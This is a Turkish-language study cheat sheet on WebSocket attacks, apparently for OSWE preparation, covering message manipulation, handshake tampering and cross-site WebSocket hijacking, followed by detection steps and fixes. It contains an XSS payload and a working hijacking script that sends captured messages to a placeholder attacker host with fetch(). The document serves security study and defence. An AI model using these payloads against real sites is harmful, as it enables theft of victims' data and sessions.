# WebSocket Attacks Cheat Sheet (OSWE odaklı + secure code review)

> **Kural:** WebSocket mesajı da bir **input source**'tur — HTTP'den farkı yok. Sunucu onu sanitize etmeden bir sink'e (DOM, SQL, OS komutu) verirse normal injection olur. OSWE'de "command injection via WebSockets" tam bu: taşıyıcı WS, zafiyet aynı.

---

## 0. WebSocket nedir
HTTP üzerinden başlayan (handshake), sonra **kalıcı, çift yönlü** bağlantıya yükseltilen protokol (`ws://` / `wss://`). Handshake normal bir HTTP isteği (`Upgrade: websocket` + `Sec-WebSocket-Key`), sonrası mesaj akışı. Chat, bildirim, canlı veri için kullanılır.

## 1. Burp workflow
- **Proxy → WebSockets history:** tüm WS mesajlarını görür.
- **Repeater (WS sekmesi):** mesajı tekrar gönder/değiştir. "Send" + yön (To server / To client).
- **Intercept:** akıştaki mesajı durdurup değiştir.
- Handshake'i de yakalarsın (normal HTTP isteği gibi) → header'larla oyna.

---

## 2. Üç saldırı sınıfı

### 2a. Manipulating WebSocket messages (mesaj içeriği → sink)
Mesaj içeriği sanitize edilmeden işleniyor. En klasik: chat mesajına XSS.
```json
{"message":"<img src=1 onerror='alert(1)'>"}
```
Sunucu bunu diğer kullanıcılara ham gönderir → onların DOM'unda çalışır (stored XSS). Aynı mantık: WS mesajı SQL sorgusuna/OS komutuna gidiyorsa SQLi/command injection.
> Not: Bazı uygulama client-side filtre uygular; **Burp'ten doğrudan WS mesajı göndererek** client filtresini atlarsın.

### 2b. Manipulating the WebSocket handshake (kurulum aşaması)
Handshake bir HTTP isteği → header'larla oyna:
- `X-Forwarded-For` / `X-Real-IP` → IP tabanlı filtre/erişim kontrolü bypass.
- Handshake'teki auth token / cookie → session ile ilgili mantık hataları.
- Yeni handshake üretmek için Burp'te handshake isteğini değiştirip tekrar bağlan.

### 2c. Cross-Site WebSocket Hijacking — CSWSH (en kritik)
WS handshake **CSRF korumasızsa** (token yok, Origin doğrulanmıyor), saldırgan sitesi kurbanın **cookie'leriyle** WS bağlantısı açar → kurbanın verisini okur/işlem yapar. WebSocket'in CSRF'i.
**Tespit:**
- Handshake'te **CSRF token var mı?** Yoksa aday.
- **Origin header** sunucuda doğrulanıyor mu? (Burp'te Origin'i değiştir, bağlantı yine kuruluyorsa doğrulanmıyor.)
- Bağlantı sadece cookie ile mi kimlik doğruluyor?
**Sömürü:** saldırgan sayfasında JS ile `new WebSocket("wss://hedef/chat")` aç; kurban ziyaret edince tarayıcısı cookie'leri gönderir, gelen mesajları saldırgana exfil et.
```html
<script>
var ws = new WebSocket("wss://TARGET/chat");
ws.onopen = () => ws.send("READY");
ws.onmessage = (e) => fetch("https://ATTACKER/?d="+encodeURIComponent(e.data));
</script>
```

---

## 3. Tespit refleksleri
1. WS mesajını yakala → içeriği bir sink'e mi gidiyor (DOM, SQL, komut)? Sanitize var mı?
2. Handshake'te CSRF token var mı? Origin doğrulanıyor mu? → CSWSH.
3. Handshake header'ları güven kararı veriyor mu (IP, rol)? → spoof.
4. Client-side filtre varsa → Burp'ten ham WS mesajı gönderip atla.

## 4. Secure code review (mülakat)
- WS mesajını işleyen handler'ı bul → girdi **doğrulanıp/escape ediliyor mu** sink'ten önce.
- Handshake'te **CSRF token kontrolü** ve **Origin allowlist** var mı.
- Her mesajda/handshake'te **yetkilendirme** yapılıyor mu (sadece cookie'ye güvenme).

**Fix:**
- WS mesajlarını da HTTP girdisi gibi doğrula/escape et (output'ta context'e göre encode).
- Handshake'e CSRF token ekle + `Origin` header'ı allowlist ile doğrula.
- `wss://` (TLS) kullan, handshake'te güçlü auth.

**Mülakat cümlesi:** *"WebSocket mesajı sıradan bir input source — sunucu sanitize etmeden sink'e verirse XSS/SQLi/command injection olur; Burp'ten doğrudan mesaj göndererek client-side filtreyi de atlarım. Handshake tarafında asıl risk CSWSH: handshake'te CSRF token yoksa ve Origin doğrulanmıyorsa, saldırgan sayfası kurbanın cookie'siyle bağlanıp veri çalar. Fix: mesajları doğrula/escape et, handshake'e CSRF token + Origin allowlist ekle."*

---

## Kaynaklar
- PortSwigger — WebSockets (3 lab: message manipulation, handshake, CSWSH)
- OWASP — WebSocket Security Cheat Sheet
- CWE-1385 — Missing Origin Validation in WebSockets

## Çalışılan
- [x] Manipulating WebSocket messages (chat XSS — `<img src=1 onerror=...>`)
- [ ] Manipulating the WebSocket handshake (X-Forwarded-For)
- [ ] Cross-site WebSocket hijacking (CSWSH)